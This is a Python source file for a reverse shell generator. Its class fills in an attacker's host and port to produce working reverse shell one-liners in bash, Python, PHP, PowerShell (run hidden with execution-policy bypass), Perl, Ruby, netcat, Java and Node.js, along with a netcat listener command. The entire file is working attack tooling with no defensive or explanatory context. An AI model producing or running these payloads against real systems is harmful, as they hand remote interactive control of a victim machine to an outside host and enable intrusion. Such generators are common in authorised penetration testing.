import random
import string

class ShellGenerator:
    def __init__(self):
        self.shells = {
            'bash': self._bash_shell,
            'python': self._python_shell,
            'php': self._php_shell,
            'powershell': self._powershell_shell,
            'perl': self._perl_shell,
            'ruby': self._ruby_shell,
            'netcat': self._netcat_shell,
            'java': self._java_shell,
            'nodejs': self._nodejs_shell,
        }
    
    def generate(self, shell_type, lhost, lport):
        if shell_type in self.shells:
            return self.shells[shell_type](lhost, lport)
        return "Shell type not supported"
    
    def get_available_shells(self):
        return list(self.shells.keys())
    
    def get_listener_command(self, port):
        return f"nc -lvnp {port}"
    
    def _bash_shell(self, lhost, lport):
        return f"bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"
    
    def _python_shell(self, lhost, lport):
        return f"""python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{lhost}",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'"""
    
    def _php_shell(self, lhost, lport):
        return f"""php -r '$sock=fsockopen("{lhost}",{lport});exec("/bin/bash -i <&3 >&3 2>&3");'"""
    
    def _powershell_shell(self, lhost, lport):
        return f"""powershell -NoP -NonI -W Hidden -Exec Bypass -Command $client = New-Object System.Net.Sockets.TCPClient("{lhost}",{lport});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"""
    
    def _perl_shell(self, lhost, lport):
        return f"""perl -e 'use Socket;$i="{lhost}";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");}};'"""
    
    def _ruby_shell(self, lhost, lport):
        return f"""ruby -rsocket -e'f=TCPSocket.open("{lhost}",{lport}).to_i;exec sprintf("/bin/bash -i <&%d >&%d 2>&%d",f,f,f)'"""
    
    def _netcat_shell(self, lhost, lport):
        return f"nc -e /bin/bash {lhost} {lport}"
    
    def _java_shell(self, lhost, lport):
        return f"""r = Runtime.getRuntime(); p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/{lhost}/{lport};cat <&5 | while read line; do \\$line 2>&5 >&5; done"] as String[]); p.waitFor();"""
    
    def _nodejs_shell(self, lhost, lport):
        return f"""(function(){{var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/bash", []); var client = new net.Socket(); client.connect({lport}, "{lhost}", function(){{client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);}}); return /a/;}})();"""
